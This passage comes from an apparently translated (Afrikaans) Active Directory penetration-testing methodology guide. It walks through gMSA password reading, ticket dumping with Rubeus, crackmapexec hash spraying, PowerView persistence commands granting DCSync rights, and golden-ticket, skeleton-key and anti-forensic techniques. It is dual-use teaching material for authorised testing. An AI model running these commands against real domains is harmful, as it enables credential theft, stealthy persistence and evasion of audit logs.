# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

’n Mislukte verstek-/NTLM-binding maak hierdie bevinding **nie** ongeldig nie: toets met `-k`, ’n FQDN wat na die DC herlei, en ’n klok wat met die KDC gesinchroniseer is. Suksesvolle module-uitvoerings skryf kandidaatlyste en verkrygde ccaches na `~/.nxc/modules/pre2k/`.<sup>[[18]](#references)[[20]](#references)</sup>

Nadat jy die rekenaarhoofentiteit gekompromitteer het, karteer sy geneste groeplidmaatskappe en uitgaande regte. Veral hoofentiteite wat in ’n gMSA se `msDS-GroupMSAMembership`-sekuriteitsbeskrywer genoem word, kan `msDS-ManagedPassword` lees; NetExec se `--gmsa`-afvoer wys die toegelate hoofentiteite en lewer die huidige NT-hutswaarde terug wanneer die rekenaar wat staaf, gemagtig is.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Beoordeel die verkrygde gMSA daarna soos enige ander aanmeldbewys: ondersoek plaaslike-/domeingroeplidmaatskap, aanmeldregte, SPN’s, delegering en bereikbare dienste voordat jy pass-the-hash probeer. Hierdie ACL-gebaseerde herwinningsmetode verskil van [Golden gMSA/dMSA](golden-dmsa-gmsa.md), wat bestuurde wagwoorde aflei nadat die KDS-wortelsleutel gekompromitteer is.<sup>[[20]](#references)</sup>

’n Rekenaarhoofentiteit kan ook uitgaande beheer oor ander rekenaarvoorwerpe of groepe hê. Nadat jy een verkry het, ondersoek sy geneste lidmaatskappe en effektiewe ACL’s afsonderlik: ’n skryfreg op ’n ander rekenaarvoorwerp kan ’n rekeningverandering moontlik maak, en groeplidmaatskapregte kan tot ’n aanmeldrol lei. 'n Vlag vir 'n opgevoer rekening, voorspelbare naamgewingskonvensie of `GenericWrite`-rand bewys op sigself nie die volledige pad nie.

'n Leesbare kopie van 'n `msDS-ManagedPassword`-blob in 'n lêer, gedeelde vouer of rugsteun is 'n afsonderlike blootstellingspad: die LDAP-lees-ACL kan nie 'n kopie beskerm wat elders gestoor is nie. Bevestig dat die data 'n bestuurde-wagwoordblob is voordat jy dit interpreteer, en onderskei dit van sowel 'n gemagtigde LDAP-lees as KDS-wortelsleutelafleiding.

### <span class="translation-source-anchor" id="kerberoast"></span>Kerberoasting

Kerberoasting behels die verkryging van **TGS-kaartjies** wat deur dienste gebruik word wat aan gebruikersrekeninge gekoppel is, en die kraak van hul enkripsie—wat op gebruikerwagwoorde gebaseer is—**vanlyn**.

Meer hieroor:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Afstandverbinding (RDP, SSH, FTP, Win-RM, ens.)

Sodra jy sekere aanmeldbewyse verkry het, kan jy kyk of jy toegang tot enige **masjien** het. Hiervoor kan jy **CrackMapExec** gebruik om volgens jou poortskanderings met verskillende protokolle aan verskeie bedieners te probeer koppel.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Plaaslike voorregte-eskalasie

As jy aanmeldbewyse of 'n sessie as 'n gewone domeingebruiker gekompromitteer het en toegang tot **enige masjien in die domein** kan verkry, soek 'n manier om **voorregte plaaslik te eskaleer en aanmeldbewyse in te samel**. Plaaslike administrateurvoorregte kan jou toelaat om **ander gebruikers se hashes** uit geheue (LSASS) en plaaslike berging (SAM) te stort.

Daar is 'n volledige bladsy in hierdie boek oor [**plaaslike voorregte-eskalasie in Windows**](../windows-local-privilege-escalation/index.html) en 'n [**kontrolelys**](../checklist-windows-privilege-escalation.md). Moet ook nie vergeet om [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) te gebruik nie.

### <span class="translation-source-anchor" id="current-session-tickets"></span>Kaartjies van die huidige sessie

Dit is baie **onwaarskynlik** dat jy **kaartjies** in die huidige gebruiker se rekening sal vind wat **jou toegang tot** onverwagte hulpbronne gee, maar jy kan kyk:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>NTLM-aflos

Met domeinaanmeldbewyse of 'n gebruikersessie kan jy NTLM-[**afl attacks**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) weer ondersoek: gewaarmerkte enumerasie- en dwangtegnieke kan aflosroetes blootlê wat tydens ongewaarmerkte verkenning nie beskikbaar was nie.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Soek na aanmeldbewyse in rekenaargedeelde vouers | SMB-gedeelde vouers

Noudat jy 'n paar basiese aanmeldbesonderhede het, behoort jy te kyk of jy enige **interessante lêers wat binne die AD gedeel word** kan **vind** . Jy kan dit met die hand doen, maar dit is 'n baie vervelige, herhalende taak (en nog meer so as jy honderde dokumente kry wat jy moet nagaan).

[**Volg hierdie skakel om meer te wete te kom oor nutsgoed wat jy kan gebruik.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>Steel NTLM-aanmeldbewyse

As jy **toegang tot ander rekenaars of gedeelde vouers** kan verkry, kan jy **lêers plaas** (soos 'n SCF-lêer) wat, indien iemand dit op een of ander manier oopmaak, 'n NTLM-verifikasie teen jou sal t**rigger** , sodat jy die **NTLM-uitdaging** kan **steel** om dit te kraak:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 Druknagmare

Hierdie kwesbaarheid het enige geverifieerde gebruiker toegelaat om die **domeinbeheerder te kompromitteer**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Privilege-eskalasie op Active Directory MET bevoorregte geloofsbriewe/sessie

**Vir die volgende tegnieke is ’n gewone domeingebruiker nie genoeg nie; jy het spesiale voorregte/geloofsbriewe nodig om hierdie aanvalle uit te voer.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Hash-onttrekking

Hopelik het jy daarin geslaag om ’n **plaaslike administrateurrekening te kompromitteer** deur [AsRepRoast](asreproast.md), [Password Spraying](password-spraying.md), [Kerberoast](kerberoast.md) te gebruik, [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), insluitend aflosaanvalle, en [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md) te gebruik, [plaaslik voorregte te eskaleer](../windows-local-privilege-escalation/index.html).\
Dan is dit tyd om al die hashes uit die geheue en plaaslik te onttrek.\
[**Lees hierdie bladsy oor verskillende maniere om die hashes te verkry.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>Deurhashing

**Sodra jy die hash van ’n gebruiker het**, kan jy dit gebruik om die gebruiker **na te maak** .\
Jy moet ’n **hulpmiddel** gebruik wat **die** **NTLM-verifikasie uitvoer deur** daardie **hash** te gebruik, **of** jy kan ’n nuwe **sessie-aanmelding** skep en daardie **hash** in **LSASS** **inspuit**, sodat daardie **hash gebruik sal word** wanneer enige **NTLM-verifikasie uitgevoer word**. Dit is die laaste opsie wat mimikatz gebruik.\
[**Lees hierdie bladsy vir meer inligting.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Deurhashing/Deursleutel

Hierdie aanval is daarop gemik om **die gebruiker se NTLM-hash te gebruik om Kerberos-kaartjies aan te vra** as ’n alternatief vir die gewone Deurhashing-aanval met die NTLM-protokol. Dit kan dus veral **nuttig wees in netwerke waar die NTLM-protokol gedeaktiveer is** en slegs **Kerberos toegelaat word** as verifikasieprotokol.


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Deurkaartejie

In die **Deurkaartejie-aanval (PTT)** steel aanvallers **’n gebruiker se verifikasiekaartjie** in plaas van hul wagwoord of hash-waardes. Die gesteelde kaartjie word dan gebruik om **die gebruiker na te maak** en ongemagtigde toegang tot hulpbronne en dienste binne ’n netwerk te verkry.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Hergebruik van geloofsbriewe

As jy die **hash** of **wagwoord** van ’n **plaaslike administrateur** het, moet jy probeer om daarmee **plaaslik aan te meld** by ander **rekenaars** .

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Let daarop dat dit nogal **geraas maak** , en **LAPS** dit sou **versag** .

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>Misbruik van MSSQL en vertroude skakels

As ’n gebruiker voorregte het om toegang tot **MSSQL-instansies te verkry**, kan hy dit dalk gebruik om **opdragte uit te voer** op die MSSQL-gasheer (indien dit as SA loop), die NetNTLM-**hash** te **steel** of selfs ’n **aflos** -**aanval** uit te voer.\
As ’n MSSQL-instansie deur ’n databasisverbinding deur ’n ander instansie vertrou word, kan ’n gebruiker met voorregte oor die gekoppelde databasis moontlik **die vertrouensverhouding gebruik om navrae op die ander instansie uit te voer**. Hierdie trustverhoudings kan gekoppel word en uiteindelik by ’n verkeerd opgestelde databasis uitkom waar die gebruiker opdragte kan uitvoer.\
**Die skakels tussen databasisse werk selfs oor woudtrustverhoudings heen.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>Misbruik van IT-bate-/ontplooiingsplatforms

Derdeparty-inventaris- en ontplooiingsuites stel dikwels kragtige paaie na geloofsbriewe en kode-uitvoering bloot. Sien:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Onbeperkte delegering

As jy enige Computer-objek met die kenmerk [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) vind en jy domeinvoorregte op die rekenaar het, sal jy TGT’s uit die geheue kan onttrek van elke gebruiker wat by die rekenaar aanmeld.\
As ’n **domeinadministrateur by die rekenaar aanmeld**, sal jy sy TGT kan onttrek en jou as hom kan voordoen deur [Pass the Ticket](pass-the-ticket.md) te gebruik.\
Danksy beperkte delegering kan jy selfs **’n drukbediener outomaties kompromitteer** (hopelik sal dit ’n DC wees).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Beperkte delegering

As ’n gebruiker of rekenaar toegelaat word vir “Beperkte delegering”, sal dit **enige gebruiker kan naboots om toegang tot sekere dienste op ’n rekenaar te verkry**.\
As jy dan die **hash van hierdie gebruiker/rekenaar kompromitteer** , sal jy **enige gebruiker kan naboots** (selfs domeinadministrateurs) om toegang tot sekere dienste te verkry.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Hulpbron-gebaseerde beperkte delegering

As jy **SKRYF** -voorregte op ’n Active Directory-objek van ’n afgeleë rekenaar het, kan jy kode met **verhoogde voorregte** uitvoer:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>Misbruik van toestemmings/ACL’s

Die gekompromitteerde gebruiker kan **interessante voorregte op sekere domeinobjekte** hê wat jou lateraal kan laat **beweeg** en voorregte kan laat **verhoog** .


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Misbruik van die drukker-spoelerdiens

As jy ’n **spoelerdiens ontdek wat binne die domein luister** , kan dit **misbruik** word om **nuwe geloofsbriewe te verkry** en **voorregte te verhoog**.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Misbruik van derdeparty-sessies

As **ander gebruikers** toegang tot die **gekompromitteerde** masjien **verkry** , is dit moontlik om **geloofsbriewe uit die geheue te versamel** en selfs **beacons in hul prosesse in te spuit** om jou as hulle voor te doen.\
Gebruikers verkry gewoonlik toegang tot die stelsel via RDP; hier is dus ’n paar aanvalle wat jy op derdeparty-RDP-sessies kan uitvoer:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** bied ’n stelsel om die **plaaslike administrateurwagwoord** op rekenaars wat aan die domein gekoppel is, te bestuur en verseker dat dit **willekeurig** is, uniek is en gereeld **verander** word. Hierdie wagwoorde word in Active Directory gestoor en toegang word deur ACL’s beperk tot slegs gemagtigde gebruikers. Met voldoende toestemmings om toegang tot hierdie wagwoorde te verkry, word dit moontlik om na ander rekenaars oor te skakel.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Sertifikaatdiefstal

Vir AD CS-inskrywing, sertifikaatkartering en opsomming voordat jy sertifikaatdiefstal of misbruik van sjablone aanpak, sien die [oorsig van AD-sertifikate](ad-certificates.md).

**Die insameling van sertifikate** vanaf die gekompromitteerde masjien kan ’n manier wees om voorregte binne die omgewing te verhoog:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Misbruik van sertifikaatsjablone

As **kwesbare sjablone** opgestel is, is dit moontlik om hulle te misbruik om voorregte te verhoog:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Ná uitbuiting met ’n rekening met hoë voorregte

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Domeinbewyse stort

Sodra jy **Domeinadministrateur** - of, nog beter, **Ondernemingsadministrateur** -voorregte verkry, kan jy die **domeindatabasis** **stort** : _ntds.dit_.

[**Meer inligting oor die DCSync-aanval is hier beskikbaar**](dcsync.md).

[**Meer inligting oor hoe om die NTDS.dit te steel, is hier beskikbaar**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

’n Leesbare rugsteunargief wat `ntds.dit` saam met die `SYSTEM`-registerkorf bevat, moet as blootgestelde domeingidsmateriaal beskou word, selfs voordat dit uitgepak is. ’n Verouderde wagwoordhash beteken nie dat ander objekkenmerke veilig is nie: velde soos `description` kan geloofsbriewe of operasionele notas bevat. Inspekteer eers die argief se lede se name en hou die uitgepakte databasisinhoud uit gewone opsommingsuitvoer.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Voorregverhoging as volharding

Sommige van die tegnieke wat vroeër bespreek is, kan vir volharding gebruik word.\
Jy kan byvoorbeeld:

- Maak gebruikers kwesbaar vir [**Kerberoast**](kerberoast.md)

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Maak gebruikers kwesbaar vir [**ASREPRoast**](asreproast.md)

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Ken [**DCSync**](#dcsync)-voorregte aan ’n gebruiker toe

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Silwerkaartjie

Die **Silwerkaartjie-aanval** skep ’n **geldige kaartjie vir dienskaartjie-uitreiking (TGS)** vir ’n spesifieke diens deur die **NTLM-hash** te gebruik (byvoorbeeld die **hash van die rekenaarrekening**). Hierdie metode word gebruik om **toegang tot die diensvoorregte te verkry**.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Goue kaartjie

’n **Goue-kaartjie-aanval** behels dat ’n aanvaller toegang verkry tot die **NTLM-hash van die krbtgt-rekening** in ’n Active Directory- (AD-)omgewing. Hierdie rekening is spesiaal omdat dit gebruik word om alle **kaartjies vir kaartjie-uitreiking (TGT’s)** te onderteken, wat noodsaaklik is vir verifikasie binne die AD-netwerk.

Sodra die aanvaller hierdie hash verkry, kan hulle **TGT's** vir enige rekening van hul keuse skep (Silver Ticket-aanval).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>Diamantkaartjie

Dit is soos Golden Tickets, maar word op so ’n manier vervals dat dit **algemene opsporingsmeganismes vir Golden Tickets omseil.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Rekeningvolharding met sertifikate**

**Om sertifikate van ’n rekening te hê of dit te kan aanvra** is ’n baie goeie manier om toegang tot die gebruiker se rekening te behou (selfs al verander hy sy wagwoord):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Domeinvolharding met sertifikate**

**Dit is ook moontlik om sertifikate te gebruik om met hoë voorregte binne die domein volhardende toegang te behou:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder-groep

Die **AdminSDHolder** -objek in Active Directory verseker die sekuriteit van **bevoorregte groepe** (soos Domain Admins en Enterprise Admins) deur ’n standaard **toegangsbeheerlys (ACL)** op hierdie groepe toe te pas om ongemagtigde veranderinge te voorkom. Hierdie funksie kan egter uitgebuit word; as ’n aanvaller die AdminSDHolder se ACL wysig om ’n gewone gebruiker volle toegang te gee, verkry daardie gebruiker uitgebreide beheer oor alle bevoorregte groepe. Hierdie sekuriteitsmaatreël, wat bedoel is om te beskerm, kan dus die teenoorgestelde uitwerking hê en ongemagtigde toegang moontlik maak tensy dit noukeurig gemonitor word.

[**Meer inligting oor die AdminDSHolder-groep hier.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>DSRM-bewyse

Binne elke **domeinbeheerder (DC)** bestaan daar ’n **plaaslike administrateur** -rekening. Deur administrateurregte op so ’n masjien te verkry, kan die plaaslike Administrateur-hash met **mimikatz** onttrek word. Daarna is ’n registerwysiging nodig om **die gebruik van hierdie wagwoord te aktiveer**, sodat afstandtoegang tot die plaaslike Administrateur-rekening moontlik word.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>ACL-volharding

Jy kan ’n **gebruiker** sekere **spesiale toestemmings** oor spesifieke domeinobjekte **gee** , wat die gebruiker in staat sal stel om **in die toekoms voorregte te eskaleer**.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Sekuriteitsbeskrywings

Die **sekuriteitsbeskrywings** word gebruik om die **toestemmings** wat ’n **objek** **oor** ’n **objek** het, te **stoor** . As jy net ’n **klein verandering** aan die **sekuriteitsbeskrywing** van ’n objek kan **aanbring** , kan jy baie interessante voorregte oor daardie objek verkry sonder om lid van ’n bevoorregte groep te wees.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Dinamiese objekte: teenforensiese maatreëls / ontduiking

Misbruik die hulpklas `dynamicObject` om kortstondige beginsels/GPO's/DNS-rekords met `entryTTL`/`msDS-Entry-Time-To-Die` te skep; hulle verwyder hulself sonder tombstones, wis LDAP-bewyse uit terwyl verweesde SID's agterbly, gebreekte `gPLink`-verwysings of DNS-antwoorde uit die kas (bv. AdminSDHolder-ACE-besoedeling of kwaadwillige `gPCFileSysPath`/AD-geïntegreerde DNS-aansture).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>Skeleton-sleutel

Verander **LSASS** in die geheue om ’n **universele wagwoord** te vestig, wat toegang tot alle domeinrekeninge verleen.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>Pasgemaakte SSP

[Vind hier uit wat ’n SSP (Security Support Provider) is.](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Jy kan jou **eie SSP** skep om die **bewyse** wat gebruik word om toegang tot die masjien te verkry, in **plainteks** **vas te lê** .


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

Dit registreer ’n **nuwe domeinbeheerder** in die AD en gebruik dit om **eienskappe te stoot** (SIDHistory, SPN’s...) op gespesifiseerde objekte **sonder** om enige **logboeke** oor die **wysigings** agter te laat. Jy **benodig DA** -regte en moet binne die **worteldomein** wees.\
Let daarop dat as jy verkeerde data gebruik, baie lelike logboeke sal verskyn.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>LAPS-volharding

Ons het voorheen bespreek hoe om voorregte te eskaleer as jy **genoeg toestemming het om LAPS-wagwoorde te lees**. Hierdie wagwoorde kan egter ook gebruik word om **volharding te handhaaf**.\
Kyk na:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Voorregte-eskalering in ’n woud – domeintrustverhoudings

Microsoft beskou die **woud** as die sekuriteitsgrens. Dit beteken dat **die kompromittering van ’n enkele domein moontlik daartoe kan lei dat die hele woud gekompromitteer word**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Basiese inligting

’n [**domeintrustverhouding**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) is ’n sekuriteitsmeganisme wat ’n gebruiker van een **domein** in staat stel om toegang tot hulpbronne in ’n ander **domein** te verkry. Dit skep in wese ’n skakel tussen die verifikasiestelsels van die twee domeine, waardeur verifikasies naatloos kan plaasvind. Wanneer domeine ’n trustverhouding opstel, ruil hulle spesifieke **sleutels** uit en behou dit binne hul **domeinbeheerders (DC’s)**; hierdie sleutels is noodsaaklik vir die integriteit van die trustverhouding.

In ’n tipiese scenario, as ’n gebruiker toegang tot ’n diens in ’n **vertroude domein** wil verkry, moet hulle eers ’n spesiale kaartjie, bekend as ’n **interrealm-TGT** , by die DC van hul eie domein aanvra. Hierdie TGT word geënkripteer met ’n gedeelde **sleutel** waaroor albei domeine ooreengekom het. Die gebruiker bied dan hierdie TGT aan die **DC van die vertroude domein** om ’n dienst kaartjie (**TGS**) te kry. Nadat die vertroude domein se DC die interrealm-TGT suksesvol bekragtig het, reik dit ’n TGS uit wat die gebruiker toegang tot die diens verleen.

**Stappe**:

1. ’n **kliëntrekenaar** in **Domein 1** begin die proses deur sy **NTLM-hash** te gebruik om ’n **kaartjie vir kaartjie-uitreiking (TGT)** van sy **domeinbeheerder (DC1)** aan te vra.
2. DC1 reik ’n nuwe TGT uit as die kliënt suksesvol geverifieer word.
3. Die kliënt versoek dan ’n **inter-ryk-TGT** van DC1, wat nodig is om toegang tot hulpbronne in **Domein 2** te verkry.
4. Die inter-ryk-TGT word geënkripteer met ’n **vertrouensleutel** wat DC1 en DC2 deel as deel van die tweerigting-domeinvertroue.
5. Die kliënt neem die inter-ryk-TGT na **Domein 2 se domeinbeheerder (DC2)**.
6. DC2 verifieer die inter-ryk-TGT met sy gedeelde vertrouensleutel en reik, indien dit geldig is, ’n **Ticket Granting Service (TGS)** uit vir die bediener in Domein 2 waartoe die kliënt toegang wil verkry.
7. Uiteindelik bied die kliënt hierdie TGS aan die bediener, wat met die bediener se rekening-hash geënkripteer is, om toegang tot die diens in Domein 2 te verkry.

### <span class="translation-source-anchor" id="different-trusts"></span>Verskillende vertrouensverhoudings

Dit is belangrik om daarop te let dat **’n vertroue eenrigting of tweerigting kan wees**. Met die tweerigting-opsie vertrou albei domeine mekaar, maar in ’n **eenrigting** -vertrouensverhouding is een van die domeine die **vertroude** domein en die ander die **vertrouende** domein. In laasgenoemde geval sal **jy slegs vanuit die vertroude domein toegang tot hulpbronne binne die vertrouende domein kan verkry**.

As Domein A Domein B vertrou, is A die vertrouende domein en B die vertroude domein. In **Domein A** is dit boonop ’n **uitgaande vertroue**; en in **Domein B** is dit ’n **inkomende vertroue**.

**Verskillende vertrouensverhoudings**

- **Ouer-kind-vertroue**: Dit is ’n algemene opstelling binne dieselfde woud, waar ’n kinderdomein outomaties ’n tweerigting-oordraagbare vertroue met sy ouerdomein het. Dit beteken in wese dat verifikasieversoeke naatloos tussen die ouer- en kinderdomein kan vloei.
- **Kruisskakel-vertroue**: Dit staan bekend as “kortpadvertroue” en word tussen kinderdomeine opgestel om verwysingsprosesse te bespoedig. In komplekse woude moet verifikasieverwysings gewoonlik opwaarts na die wortel van die woud en dan afwaarts na die teikendomein beweeg. Deur kruisskakels te skep, word die roete verkort, wat veral voordelig is in geografies verspreide omgewings.
- **Eksterne vertroue**: Dit word tussen verskillende, onverwante domeine opgestel en is van nature nie-oordraagbaar. Volgens [Microsoft se dokumentasie](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>) is eksterne vertroue nuttig om toegang te verkry tot hulpbronne in ’n domein buite die huidige woud wat nie deur ’n woudvertroue gekoppel is nie. Sekuriteit word versterk deur SID-filtrering met eksterne vertroue.
- **Wortelboomvertroue**: Hierdie vertroue word outomaties tussen die worteldomein van die woud en ’n nuut bygevoegde wortelboom opgestel. Hoewel wortelboomvertroue nie algemeen voorkom nie, is dit belangrik om nuwe domeinbome by ’n woud te voeg, sodat hulle ’n unieke domeinnaam kan behou en tweerigting-oordraagbaarheid verseker word. Meer inligting is beskikbaar in [Microsoft se gids](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>).
- **Woudvertroue**: Hierdie tipe vertroue is ’n tweerigting-oordraagbare vertroue tussen twee worteldomeine van woude, en dwing ook SID-filtrering af om sekuriteitsmaatreëls te verbeter.
- **MIT-vertroue**: Hierdie vertroue word met nie-Windows-Kerberos-domeine gevestig wat aan [RFC4120](https://tools.ietf.org/html/rfc4120) voldoen. MIT-vertroue is ietwat meer gespesialiseerd en is geskik vir omgewings wat integrasie met Kerberos-gebaseerde stelsels buite die Windows-ekosisteem vereis.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>Ander verskille in **vertrouensverhoudings**

- ’n Vertrouensverhouding kan ook **transitief** wees (A vertrou B, B vertrou C, dus vertrou A vir C) of **nie-transitief** wees.
- ’n Vertrouensverhouding kan opgestel word as **tweerigtingvertroue** (albei vertrou mekaar) of as **eenrigtingvertroue** (slegs een van hulle vertrou die ander).

### <span class="translation-source-anchor" id="attack-path"></span>Aanvalspad

1. **Tel** die vertrouensverhoudings op
2. Kyk of enige **sekuriteitsbeginsel** (gebruiker/groep/rekenaar) **toegang** tot hulpbronne van die **ander domein** het, moontlik via ACE-inskrywings of deur lid te wees van groepe in die ander domein. Soek na **verhoudings oor domeine heen** (die trust is waarskynlik hiervoor geskep).
   1. Kerberoasting kan in hierdie geval nog ’n opsie wees.
3. **Kompromitteer** die **rekeninge** wat deur domeine kan **beweeg** .

Aanvallers met toegang tot hulpbronne in ’n ander domein kan dit deur drie hoofmeganismes verkry:

- **Lidmaatskap van plaaslike groepe**: Beginsels kan by plaaslike groepe op masjiene gevoeg word, soos die “Administrators”-groep op ’n bediener, wat hulle aansienlike beheer oor daardie masjien gee.
- **Lidmaatskap van groepe in ’n vreemde domein**: Beginsels kan ook lede wees van groepe binne die vreemde domein. Die doeltreffendheid van hierdie metode hang egter af van die aard van die trust en die omvang van die groep.
- **Toegangsbeheerlyste (ACL’s)**: Beginsels kan in ’n **ACL** gespesifiseer word, veral as entiteite in **ACE’s** binne ’n **DACL**, wat hulle toegang tot spesifieke hulpbronne gee. Vir diegene wat dieper wil delf in die werking van ACL’s, DACL’s en ACE’s, is die witskrif met die titel “[An ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)” ’n onskatbare hulpbron.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>Vind eksterne gebruikers/groepe met toestemmings

Jy kan **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** nagaan om vreemde sekuriteitsbeginsels in die domein te vind. Dit sal gebruikers/groepe van **’n eksterne domein/woud** wees.

Jy kan dit in **Bloodhound** nagaan of powerview gebruik:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Privilegie-eskalasie van kind na ouer in ’n woud

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Ander maniere om domeintrusts op te tel:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
